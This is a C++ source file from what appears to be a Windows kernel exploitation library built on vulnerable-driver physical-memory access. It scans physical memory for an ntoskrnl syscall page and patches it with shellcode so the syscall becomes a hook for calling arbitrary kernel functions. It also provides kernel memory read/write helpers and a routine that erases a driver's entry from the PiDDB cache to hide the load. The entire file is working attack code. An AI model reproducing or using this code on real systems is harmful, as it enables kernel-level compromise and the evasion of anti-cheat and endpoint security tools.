#include "vdm_ctx.hpp"

namespace vdm
{
	vdm_ctx::vdm_ctx()
	{
		// already found the syscall's physical page...
		if (vdm::syscall_address.load() && vdm::syscall_proc.load())
			return;

		if (!vdm::ntoskrnl)
		{
			char sys_dir[MAX_PATH]{};
			UINT len = GetSystemDirectoryA(sys_dir, MAX_PATH);
			std::string nt_path = (len > 0 && len < MAX_PATH)
				? (std::string(sys_dir, len) + "\\ntoskrnl.exe")
				: std::string("ntoskrnl.exe");
			vdm::ntoskrnl = reinterpret_cast<std::uint8_t*>(
				LoadLibraryExA(nt_path.c_str(), NULL, DONT_RESOLVE_DLL_REFERENCES));
		}
		if (!vdm::ntoskrnl)
			return;

		HMODULE ntdll_mod = GetModuleHandleA("ntdll.dll");
		if (!ntdll_mod) ntdll_mod = LoadLibraryA("ntdll.dll");
		if (!ntdll_mod) return;

		static constexpr const char* kCandidates[] = {
			"NtShutdownSystem",
			"NtDeleteAtom",
			"NtQueryInformationAtom",
			"NtAddAtom"
		};

		for (const char* name : kCandidates)
		{
			const auto proc = GetProcAddress(ntdll_mod, name);
			const auto rva = static_cast<std::uint32_t>(reinterpret_cast<std::uintptr_t>(
				util::get_kmodule_export("ntoskrnl.exe", name, true)));
			if (!proc || !rva || (rva % PAGE_4KB) + 32 > PAGE_4KB)
				continue;

			vdm::nt_rva = rva;
			vdm::nt_page_offset = rva % PAGE_4KB;
			vdm::syscall_proc.store(proc);

			// For NtShutdownSystem use invalid action 0x13371337 so it returns
			// STATUS_INVALID_PARAMETER harmlessly if a write ever misses;
			// for PAGE-section atom syscalls touch with NULL to fault the page in.
			void* test_arg1 = (std::strcmp(name, "NtShutdownSystem") == 0)
				? reinterpret_cast<void*>(0x13371337ULL)
				: nullptr;
			if (std::strcmp(name, "NtShutdownSystem") != 0)
				reinterpret_cast<NTSTATUS(__fastcall*)(void*, void*)>(proc)(test_arg1, nullptr);

			std::vector<std::thread> search_threads;
			for (auto ranges : util::pmem_ranges)
				search_threads.emplace_back(std::thread(
					&vdm_ctx::locate_syscall,
					this,
					ranges.first,
					ranges.second
				));

			for (std::thread& search_thread : search_threads)
				search_thread.join();

			if (vdm::syscall_address.load())
				return;
		}
		vdm::syscall_proc.store(nullptr);
	}

	bool vdm_ctx::rkm(void* dst, void* src, std::size_t size)
	{
		static const auto ntoskrnl_memcpy =
			util::get_kmodule_export("ntoskrnl.exe", "memcpy");
		if (!ntoskrnl_memcpy || !dst || !src || size == 0)
			return false;

		return this->syscall<decltype(&memcpy)>(
			ntoskrnl_memcpy, dst, src, size) != nullptr;
	}

	bool vdm_ctx::wkm(void* dst, void* src, std::size_t size)
	{
		static const auto ntoskrnl_memcpy =
			util::get_kmodule_export("ntoskrnl.exe", "memcpy");
		if (!ntoskrnl_memcpy || !dst || !src || size == 0)
			return false;

		return this->syscall<decltype(&memcpy)>(
			ntoskrnl_memcpy, dst, src, size) != nullptr;
	}

	void vdm_ctx::locate_syscall(std::uintptr_t address, std::uintptr_t length) const
	{
		if (nt_page_offset + 32 > PAGE_4KB)
			return;

		const auto page_data =
			reinterpret_cast<std::uint8_t*>(
				VirtualAlloc(
					nullptr,
					PAGE_4KB, MEM_COMMIT | MEM_RESERVE,
					PAGE_READWRITE
				));
		if (!page_data)
			return;

		for (auto page = 0ull; page < length; page += PAGE_4KB)
		{
			if (vdm::syscall_address.load())
				break;

			if (address + page < 0x100000ULL)
				continue;

			if (!read_phys(reinterpret_cast<void*>(address + page), page_data, PAGE_4KB))
				continue;

			// check the first 32 bytes of the syscall, if its the same, test that its the correct
			// occurrence of these bytes (since dxgkrnl is loaded into physical memory at least 2 times now)...
			if (!memcmp(page_data + nt_page_offset, ntoskrnl + nt_rva, 32))
				if (valid_syscall(reinterpret_cast<void*>(address + page + nt_page_offset)))
					syscall_address.store(
						reinterpret_cast<void*>(
							address + page + nt_page_offset));
		}
		VirtualFree(page_data, 0, MEM_RELEASE);
	}

	bool vdm_ctx::valid_syscall(void* syscall_addr) const
	{
		static std::mutex syscall_mutex;
		syscall_mutex.lock();

		const auto proc = vdm::syscall_proc.load();
		if (!proc)
		{
			syscall_mutex.unlock();
			return false;
		}

		// 0:  48 31 c0    xor rax, rax
		// 3 : c3          ret
		std::uint8_t shellcode[] = { 0x48, 0x31, 0xC0, 0xC3 };
		std::uint8_t orig_bytes[sizeof shellcode];

		// save original bytes and install shellcode...
		if (!read_phys(syscall_addr, orig_bytes, sizeof orig_bytes))
		{
			syscall_mutex.unlock();
			return false;
		}
		if (!write_phys(syscall_addr, shellcode, sizeof shellcode))
		{
			syscall_mutex.unlock();
			return false;
		}
		std::uint8_t verify_bytes[sizeof shellcode]{};
		if (!read_phys(syscall_addr, verify_bytes, sizeof verify_bytes) ||
			memcmp(verify_bytes, shellcode, sizeof shellcode) != 0)
		{
			write_phys(syscall_addr, orig_bytes, sizeof orig_bytes);
			syscall_mutex.unlock();
			return false;
		}

		void* test_arg1 = (proc == GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtShutdownSystem"))
			? reinterpret_cast<void*>(0x13371337ULL)
			: nullptr;
		auto result = reinterpret_cast<NTSTATUS(__fastcall*)(void*, void*)>(proc)(test_arg1, nullptr);
		write_phys(syscall_addr, orig_bytes, sizeof orig_bytes);
		syscall_mutex.unlock();
		return result == STATUS_SUCCESS;
	}

	bool vdm_ctx::clear_piddb_cache(const std::string& file_name, const std::uint32_t timestamp)
	{
		static const auto piddb_lock =
			util::memory::get_piddb_lock();

		static const auto piddb_table =
			util::memory::get_piddb_table();

		if (!piddb_lock || !piddb_table)
			return false;

		static const auto ex_acquire_resource =
			util::get_kernel_export(
				"ntoskrnl.exe",
				"ExAcquireResourceExclusiveLite"
			);

		static const auto lookup_element_table =
			util::get_kernel_export(
				"ntoskrnl.exe",
				"RtlLookupElementGenericTableAvl"
			);

		static const auto release_resource =
			util::get_kernel_export(
				"ntoskrnl.exe",
				"ExReleaseResourceLite"
			);

		static const auto delete_table_entry =
			util::get_kernel_export(
				"ntoskrnl.exe",
				"RtlDeleteElementGenericTableAvl"
			);

		if (!ex_acquire_resource || !lookup_element_table || !release_resource)
			return false;

		PiDDBCacheEntry cache_entry;
		const auto drv_name = std::wstring(file_name.begin(), file_name.end());
		cache_entry.time_stamp = timestamp;
		RtlInitUnicodeString(&cache_entry.driver_name, drv_name.data());

		using ExAcquireResourceExclusiveLite = BOOLEAN(__stdcall*)(void*, bool);
		using RtlLookupElementGenericTableAvl = PIDCacheobj * (__stdcall*) (void*, void*);
		using RtlDeleteElementGenericTableAvl = bool(__stdcall*)(void*, void*);
		using ExReleaseResourceLite = bool(__stdcall*)(void*);

		//
		// ExAcquireResourceExclusiveLite
		//
		if (!syscall<ExAcquireResourceExclusiveLite>(ex_acquire_resource, piddb_lock, true))
			return false;

		//
		// RtlLookupElementGenericTableAvl
		//
		PIDCacheobj* found_entry_ptr =
			syscall<RtlLookupElementGenericTableAvl>(
				lookup_element_table,
				piddb_table,
				reinterpret_cast<void*>(&cache_entry)
				);

		if (found_entry_ptr)
		{

			//
			// unlink entry.
			//
			PIDCacheobj found_entry = rkm<PIDCacheobj>((uintptr_t)found_entry_ptr);
			LIST_ENTRY NextEntry = rkm<LIST_ENTRY>((uintptr_t)found_entry.list.Flink);
			LIST_ENTRY PrevEntry = rkm<LIST_ENTRY>((uintptr_t)found_entry.list.Blink);

			PrevEntry.Flink = found_entry.list.Flink;
			NextEntry.Blink = found_entry.list.Blink;

			wkm<LIST_ENTRY>((uintptr_t)found_entry.list.Blink, PrevEntry);
			wkm<LIST_ENTRY>((uintptr_t)found_entry.list.Flink, NextEntry);

			//
			// delete entry.
			//
			syscall<RtlDeleteElementGenericTableAvl>(delete_table_entry, piddb_table, found_entry_ptr);

			//
			// ensure the entry is 0
			//
			auto result = syscall<RtlLookupElementGenericTableAvl>(
				lookup_element_table,
				piddb_table,
				reinterpret_cast<void*>(&cache_entry)
				);

			syscall<ExReleaseResourceLite>(release_resource, piddb_lock);
			return !result;
		}
		syscall<ExReleaseResourceLite>(release_resource, piddb_lock);
		return false;
	}
}